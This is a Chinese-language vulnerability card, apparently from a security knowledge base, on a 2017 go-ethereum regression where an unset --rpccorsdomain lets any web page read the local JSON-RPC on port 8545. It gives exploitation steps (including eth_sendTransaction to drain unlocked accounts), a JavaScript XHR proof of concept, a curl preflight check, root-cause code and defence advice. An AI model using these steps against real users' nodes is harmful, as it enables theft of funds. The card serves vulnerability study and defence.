---
id: web-generic-cors-geth-http-rpc-default-cors-allow-all-origins
title: go-ethereum HTTP RPC 默认 CORS 允许所有域（commit 5e29f4b 回归）：未设 --rpccorsdomain 时空 allowedOrigins 数组被 rs/cors 判为 allowedOriginsAll，任意网页可直接 XHR localhost:8545 JSON-RPC 并读响应
type: scenario
domain: web
path: web/generic/cors
technique: geth-http-rpc-default-cors-allow-all-origins
tags:
- web
- cors
- ethereum
- geth
- json-rpc
- browser
- localhost
- rpc
- same-origin-policy
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-17'
updated: '2026-12-17'
affected_versions: go-ethereum commit 5e29f4b（2017-04-12）之后（审计时 2017-04-25 未修复）
verification:
  verified_by: V1358
  verified_at: '2026-12-17T11:05:07+08:00'
  notes: '已对照原文全文与唯一图片（封面图）核对：commit 5e29f4b（2017-04-12 起）后 newCorsHandler 改为接收 []string 默认空数组、rs/cors 对 len(AllowedOrigins)==0 置 allowedOriginsAll=true（Listing 1-3）、OPTIONS 预检 Origin: foobar 回显 Access-Control-Allow-Origin: foobar（Listing 4/5）、原文 JS XHR POST localhost:8545 rpc_modules PoC 均与卡片一致；affected_versions 复核：原文明确写『在 commit 5e29f4b 中(从2017年4月12日开始)——同源策略可以被绕过』且审计报告完成于 2017-04-25、建议显式限制默认 CORS，属原文明确给出的受影响代码边界（非测试环境版本），保留；其余 DoS/理论/建议类发现（16.8MB 与 65KB 分配、qosReduceConfidence 零除、intPool、Transfer 负值（RLP 隐式阻止）、jsre PRNG、ethash 竞态、71 依赖、two-time-pad 已知问题）原文自评不可利用或无攻击向量，0 卡跳过成立；dedup 仅 related（既有 geth DNS 重绑定卡前提是不返回 CORS 头，机制相反），非重复；未实测复现。'
url: /docs/web/generic/cors/web-generic-cors-geth-http-rpc-default-cors-allow-all-origins/
draft: false
kb_aliases:
- geth 默认 CORS 允许所有域
- go-ethereum HTTP RPC CORS
- --rpccorsdomain 默认值
- geth rpc_modules 跨域
- localhost:8545 浏览器跨域
- Ethereum RPC CORS bypass
- rs/cors allowedOriginsAll
---

## 一句话结论

go-ethereum 的 HTTP RPC（`geth --rpc`，默认 8545）在 commit 5e29f4b（2017-04-12）之后把 `allowedOrigins` 从逗号分隔字符串改为字符串数组：用户未配置 `--rpccorsdomain` 时默认是空数组，`rs/cors` 中间件对 `len(options.AllowedOrigins) == 0` 置 `allowedOriginsAll = true`（默认允许所有域），于是浏览器里任意来源（含本地文件系统 null origin）的页面都能跨域 POST `http://localhost:8545` 调用 JSON-RPC 并读取响应（原文 PoC 以 `rpc_modules` 验证）。

## 原理

- `geth --rpc` 在 8545 端口启动 HTTP JSON-RPC 服务，默认只开放 public API（admin/debug 等私有 API 需显式开启）。浏览器同源策略与默认 CORS 配置本应限制网页跨域访问 RPC、并限制 XSS 直接打 RPC API。
- `--rpccorsdomain "domain"` 配置 allowed origins（逗号分隔多个域，或 `*`）；不配置时默认 CORS 行为是漏洞所在。
- commit 5e29f4b 之前（Listing 1）：`newCorsHandler(srv, corsString string)` 把 `strings.Split(corsString, ",")` 的结果塞进 `AllowedOrigins`；默认空字符串 split 后是 `[""]`（含一个空字符串的数组），`rs/cors` 不认为它“为空”，于是不返回 `Access-Control-Allow-Origin`（Listing 4 无该头）。
- commit 5e29f4b 之后（Listing 2）：`newCorsHandler(srv, allowedOrigins []string)` 直接接收数组，默认值为空数组；`rs/cors` 的 `cors.go`（Listing 3）：
  ```
  if len(options.AllowedOrigins) == 0 {
      // Default is all origins
      c.allowedOriginsAll = true
  }
  ```
  → 空配置等价于允许所有域：任意 `Origin` 都会被回显 `Access-Control-Allow-Origin: <origin>`（Listing 5 回显 `Access-Control-Allow-Origin: foobar`）。
- 复现（原文）：`geth -rpc` 不指定 allowed origins，对 `OPTIONS /` 发 `Origin: foobar` 预检，比较 commit 5e29f4b 前后的 CORS 头。
- 利用：任意来源页面（含 `file://` 的 null origin）用 XHR POST `http://localhost:8545`（`Content-Type: application/json`）发送 JSON-RPC，可读响应。可达范围为 HTTP RPC 默认开放的 public API（如 `rpc_modules`、`eth_*`、`net_*`、`web3_*`）；若账户未锁定，`eth_sendTransaction` 一类公共方法可直接转走以太币（与 DNS 重绑定卡同一终点，但无需重绑定）。
- 修复建议（原文）：CORS 默认配置显式限制（如只允许 localhost，或不设 CORS 头），不要依赖外部选择安全默认。

## 触发条件

- 受害者本机运行 `geth --rpc`（8545 HTTP RPC）且未显式配置 `--rpccorsdomain`。
- go-ethereum 为 commit 5e29f4b（2017-04-12）之后、审计时（2017-04-25）尚未修复的代码。
- 受害者浏览器访问攻击者可控网页（或站点存在 XSS）。
- 要调用私有 API（admin/debug）还需其被显式开启；默认只有 public API。

## 利用步骤

1. 确认受害者本机有 geth HTTP RPC 监听 8545（如来自目标环境判断或页面探测）。
2. 构造任意来源的 JS：XHR POST `http://localhost:8545`，`Content-Type: application/json`，body 为 `{"jsonrpc":"2.0","method":"rpc_modules","params":[],"id":67}`。
3. 浏览器读回响应（如 `Modules: ...` 模块列表），证明跨域读 JSON-RPC 成立。
4. 继续调用 public API（`eth_accounts`、`eth_sendTransaction` 等）；账户 unlocked 时可转账。
5. 复现验证：`geth -rpc` 未设 rpccorsdomain 时对 8545 发 `OPTIONS` 预检带 `Origin: foobar`，看是否回 `Access-Control-Allow-Origin: foobar`。

## PoC

```javascript
// 原文 PoC：任意来源（含 file:// null origin）页面可执行
var xhr = new XMLHttpRequest();
xhr.open("POST", "http://localhost:8545", true);
xhr.setRequestHeader("Content-Type", "application/json");
xhr.onreadystatechange = function() {
    if (xhr.readyState == XMLHttpRequest.DONE && xhr.status == 200) {
        console.log("Modules: " + xhr.responseText);
    }
}
xhr.send('{"jsonrpc":"2.0","method":"rpc_modules","params":[],"id":67}')
```

```text
# 复现（Listing 4/5）：commit 5e29f4b 之前无 Access-Control-Allow-Origin；
# 之后任意 Origin 被回显：
$ curl -i -X OPTIONS -H "Access-Control-Request-Method: POST" \
    -H "Access-Control-Request-Headers: content-type" \
    -H "Origin: foobar" http://localhost:8545
HTTP/1.1 200 OK
Access-Control-Allow-Headers: Content-Type
Access-Control-Allow-Methods: POST
Access-Control-Allow-Origin: foobar
Access-Control-Max-Age: 600
```

```go
// 根因（Listing 2/3）
func newCorsHandler(srv *Server, allowedOrigins []string) http.Handler {   // 默认空数组
    c := cors.New(cors.Options{ AllowedOrigins: allowedOrigins, ... })
    return c.Handler(srv)
}
// vendor/github.com/rs/cors/cors.go
if len(options.AllowedOrigins) == 0 {
    // Default is all origins
    c.allowedOriginsAll = true
}
```

## 变体与关联

- 关联 [[web-generic-cors-ethereum-geth-jsonrpc-dns-rebinding-steal-eth]]：同一终点（浏览器打 localhost:8545 JSON-RPC，读 eth_accounts、unlocked 时 eth_sendTransaction）；那条路径是 geth「不返回任何 CORS 头」时需用 DNS 重绑定绕过同源策略，本卡是 commit 5e29f4b 回归导致「默认 CORS 允许所有域」，无需重绑定可直接 XHR 读响应。
- 变体：任意「默认 CORS 通配 / 回显任意 Origin」的本地或内部服务同理（见 [[web-generic-cors-wildcard-star-anonymous-read]]）；显式 `--rpccorsdomain "*"` 同样全放行。
- 边界：显式配置了 `--rpccorsdomain` 白名单、或版本在 commit 5e29f4b 之前/修复之后则不成立；私有 API 默认未在 HTTP RPC 暴露时限 public API；受害者未运行 geth RPC 则无影响。

## 检测与防御

- 防御：`--rpccorsdomain` 显式设置白名单（如 `http://localhost`），或不开 HTTP RPC；升级到修复后的 go-ethereum；HTTP RPC 只暴露必要 API，敏感 API 走 IPC；JSON-RPC 加鉴权/校验 Host、Origin 头。
- 检测：geth 端出现来自浏览器 Origin 的 JSON-RPC 请求；对 8545 的跨域预检（OPTIONS + Origin）；网页侧对 localhost:8545 的异常 XHR。
- 加固：浏览器私有网络访问（PNA）限制公网页面访问本地地址；钱包账户不要长期 unlocked。
